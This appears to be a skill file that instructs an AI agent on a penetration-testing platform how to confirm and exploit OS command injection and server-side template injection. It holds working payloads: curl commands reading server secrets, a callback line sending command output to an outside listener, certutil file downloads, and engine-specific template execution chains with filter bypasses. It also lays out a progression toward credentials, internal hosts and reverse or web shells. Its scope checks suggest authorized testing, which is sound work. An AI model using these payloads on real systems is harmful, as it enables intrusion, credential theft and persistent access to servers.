---
name: web-inject
description: Confirm and exploit OS command injection and server-side template injection in a parameter. Use when input reaches a system command (lookup, ping, fetch, export, convert, archive features, host or path parameters) or is rendered through a template (email, PDF, report, greeting pages, fields echoed with template syntax). Proves execution by output, timing or callback, names the template engine and runs commands or reads files on the server.
---

# Command and Template Injection

Both classes end in code execution on the server. The probes prove execution first, then the working payload is reused by hand for whatever the task needs. They are plain Python (standard library only) and run from the Intent directory.

## Before you run

1. Target hosts must be inside the task scope (check `list_assets` and any [Operational constraints]).
2. Bash has no stdin: nothing here prompts. Request files are raw HTTP: request line, headers, a blank line, the body. Copy a real request from the traffic capture (`traffic_get <id>`) or write it from the endpoint description.
3. Three placeholders mark the injection point: `{payload}` is URL-encoded in the path and raw in the body, `{payload_form}` form-encodes, `{payload_json}` escapes for JSON bodies.

## Command injection

### 1. Where to look

Parameters that end in a shell: `host`, `ip`, `addr`, `cmd`, `exec`, `command`, `query` (lookup features), `ping`, `dns`, `url` and `path` in fetch, import, export, convert, compress, preview and antivirus features, `filename` in backup or archive features, `template` fields in report and mail generators. Headers count when the value is used for lookups or passed on: `User-Agent`, `Referer`, `X-Forwarded-For`, `Host`.

### 2. Probe

```bash
python3 ${SKILL_DIR}/scripts/cmdi_probe.py --url "https://host.example.com/api/ping" --param host --base 127.0.0.1 --sleep 5
python3 ${SKILL_DIR}/scripts/cmdi_probe.py --request-file ping.txt --sleep 5 --set output,time,callback --listen 18080
python3 ${SKILL_DIR}/scripts/cmdi_probe.py --url "https://host.example.com/api/lookup" --param host --method POST --data "type=A&host=" --base localhost --shell cmd
```

`ping.txt` for the second form:

```
GET /api/ping?host=127.0.0.1{payload} HTTP/1.1
Host: host.example.com
```

| Option | Meaning |
|---|---|
| `--request-file` / `--url` with `--param` | raw request with a placeholder, or a URL whose query or form parameter gets the payload (`--data` makes it a POST) |
| `--base` | the legitimate value placed before every payload (`127.0.0.1;id`): keep the original command working so `&&` and `\|\|` can be judged |
| `--shell sh` / `cmd` | syntax of the target: `;` `\|` `&&` `\|\|` `` ` `` `$()` newline, or `&` `\|` `&&` `\|\|` for cmd.exe |
| `--set output,time,callback` | test sets: output markers, time delays, callbacks to a listener the script starts |
| `--sleep N` | delay for the time-based payloads (default 5) |
| `--listen PORT` | starts an HTTP listener on the worker and adds `curl`, `wget`, `python3` and `/dev/tcp` callback payloads; the target must be able to reach the worker |
| `--skip a,b` | techniques to leave out |
| `--delay` / `--timeout` | seconds between requests / per request (default 0.2 / 15 + sleep) |

How it decides:

- **output**: `echo CM""DI<nonce>` prints `CMDI<nonce>`; the split constant never appears in the payload, so a reflection cannot fake it. `id` or `/etc/passwd` content in the response counts as well. Applies to `;`, `|`, `&&`, newline, and `&`, `|`, `&&` on cmd (`echo %COMSPEC%`).
- **time**: `sleep N` (cmd: `ping -n N+1 127.0.0.1`) against a control request with the same technique and a harmless command. A delay counts when it is at least 80% of N, the control is under half, and a second run delays again. This is the set that catches `$(...)` and backticks, where the output of the inner command is not printed.
- **callback**: the listener records `GET /cmdi-<technique>-<nonce>`; any hit proves execution even when the response shows nothing.

Read the table as a list of usable separators. `||` stays empty while the base command succeeds; that is expected.

### 3. Exploit

Take a technique that worked and run commands with `curl`, so the proof requests are recorded:

```bash
curl -s -i "https://host.example.com/api/ping?host=127.0.0.1;id"
curl -s -i "https://host.example.com/api/ping?host=127.0.0.1;uname%20-a;hostname"
curl -s -i "https://host.example.com/api/ping?host=127.0.0.1;ls%20-la%20/app"
curl -s -i "https://host.example.com/api/ping?host=127.0.0.1;cat%20/app/.env"
```

Progression that turns execution into impact: `id`, `uname -a`, `hostname` → working directory, `ps aux`, `crontab -l`, environment (`env`, `/proc/self/environ`) → application configuration and secrets (database URL, API keys, cloud credentials `~/.aws/credentials`, SSH keys in `~/.ssh`) → reachable internal hosts (`cat /etc/hosts`, `ip route`, `ss -lnt`) → database access with the found credentials → when the task needs a foothold, a reverse shell or a web shell in the upload directory.

When output is not returned, use the callback channel: `;curl -s http://<worker>:18080/$(id|base64 -w0)` with a listener (`python3 -m http.server 18080` in the background), or encode data in timing (`[ "$(cut -c1 /etc/hostname)" = "a" ] && sleep 5`).

Windows (`--shell cmd`): `&whoami`, `&type C:\inetpub\wwwroot\web.config`, `&dir C:\`, `powershell -enc <base64>` for longer scripts, `certutil -urlcache -f http://<worker>/x x.exe` to pull a file.

## Template injection

### 1. Probe

```bash
python3 ${SKILL_DIR}/scripts/ssti_probe.py --url "https://host.example.com/greet" --param name
python3 ${SKILL_DIR}/scripts/ssti_probe.py --request-file greet.txt --detect-only
python3 ${SKILL_DIR}/scripts/ssti_probe.py --url "https://host.example.com/report" --param template --method POST --data "template=" --exec jinja2,twig
python3 ${SKILL_DIR}/scripts/ssti_probe.py --url "https://host.example.com/greet" --param name --callback http://10.0.0.5:9000
```

| Option | Meaning |
|---|---|
| `--request-file` / `--url` with `--param` | same as the command probe |
| `--prefix` / `--suffix` | text wrapped around every payload (close a string, add an expression) |
| `--detect-only` | arithmetic probes only, no execution payloads |
| `--exec a,b` | run the execution payloads of these engine families even when no probe evaluated |
| `--callback URL` | adds payloads that make the server fetch `URL/tti-<family>-<name>-<nonce>` for engines whose payloads return nothing |

How it decides: 14 syntax probes (`{{7*7}}`, `${7*7}`, `{7*7}`, `<%= 7*7 %>`, `#{7*7}`, `@(7*7)`, Velocity, OGNL, FreeMarker, Thymeleaf) each run twice with different numbers (7×7, then 13×17). Both results must appear and be absent from the baseline page, so a price of 49.99 is not a hit. `{{7*'7'}}` returning 49 names Jinja2 or Smarty, returning `7777777` names Twig. The probes list which payloads are reflected unchanged and which answer with an engine error (`Twig_Error`, `jinja2.exceptions`, `freemarker.core`, `org.thymeleaf`, `SpelEvaluation`): an error means the template is parsed, the payload needs adjusting.

### 2. Engine table

| Syntax that evaluated | Engine family | Execution payload (run automatically by the probe) |
|---|---|---|
| `{{7*7}}`, `{{7*'7'}}` = 49 | Jinja2 (Python) | `{{cycler.__init__.__globals__.os.popen('id').read()}}`, also `lipsum.__globals__`, `config.__class__.__init__.__globals__` |
| `{{7*7}}`, `{{7*'7'}}` = `7777777` | Twig (PHP) | `{{['id']\|map('system')}}`, `{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}` |
| `${7*7}` | FreeMarker, Thymeleaf, Spring EL, Mako | `<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}`; `${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}`; Mako: `${__import__('os').popen('id').read()}` |
| `{7*7}` | Smarty, Python f-string or `.format` | `{system('id')}`; `{__import__('os').popen('id').read()}` |
| `<%= 7*7 %>` | ERB (Ruby), EJS (Node) | `<%= \`id\` %>`; `<%= process.mainModule.require('child_process').execSync('id') %>` |
| `#{7*7}` | Ruby interpolation, JSF | `<%= File.read('/etc/passwd') %>` inside an ERB context |
| `@(7*7)` | Razor (C#) | `@System.IO.File.ReadAllText('/etc/passwd')`; `@(System.Diagnostics.Process.Start('cmd','/c id'))` |
| `#set($x=7*7)${x}` | Velocity | reflection chain through `$x.class.forName('java.lang.Runtime')` (included in the probe) |
| `%{7*7}` | OGNL (Struts) | `%{#rt=@java.lang.Runtime@getRuntime(),#rt.exec('id')}` (no output: pair with `--callback`) |

When single quotes are stripped, the probe repeats each execution payload with double quotes and reports `double quotes`.

### 3. Work a filter

- Output HTML-encoded: switch to callbacks (`--callback`) or read results through time delays.
- `{{` blocked: Jinja statement syntax `{%import os%}{{os.popen('id').read()}}` or `{% with %}`; Twig `{%apply%}`.
- Dots blocked: `{{()|attr('__class__')|attr('__base__')|attr('__subclasses__')()}}`, `{{cycler['__init__']['__globals__']['os']['popen']('id')['read']()}}`.
- Quotes blocked: take the command from another parameter: `{{cycler.__init__.__globals__.os.popen(request.args.c).read()}}` with `?c=id`.
- Keywords blocked: string concatenation `{{''['__cla'+'ss__']}}`, `request.application.__globals__['__builtins__']`, Jinja globals filter with `|join`.
- Sandbox (Twig sandboxed, Jinja SandboxedEnvironment): look for allowed callable globals, `filter` and `map` with `system`, or the `_self.env` object.

## Write back

- `report_finding`: `vulnclass` `Command Injection` or `Server-Side Template Injection`; `severity` critical once a command runs, high when only expression evaluation is proven; `summary` with URL, parameter and the technique; `evidence` = the probe lines, the exact payload and the command output (`id`, file content, callback hit); `traffic_refs` for the `curl` proof requests; `intent_id`.
- `record_fact`: techniques that were filtered, engines that only raise errors, parameters that are not injectable (saves the next worker the time).
- `record_intelligence`: credentials, keys and internal hosts found through the execution channel.
- `insert_assets`: internal hosts and ports learned from `/etc/hosts`, `ss -lnt` or cloud metadata.
- Commands that delete or overwrite data on the target are blocked by the platform; reading, listing and privilege checks are not.

## Rules

- Time-based sets are slow by design; keep `--sleep` at 10 or below and give Bash `timeout_ms` of at least 10 × sleep × techniques.
- On 429 or WAF block pages lower `--delay` frequency and continue with the remaining techniques; a WAF that blocks one spelling is a fact to record, the other spellings often pass.
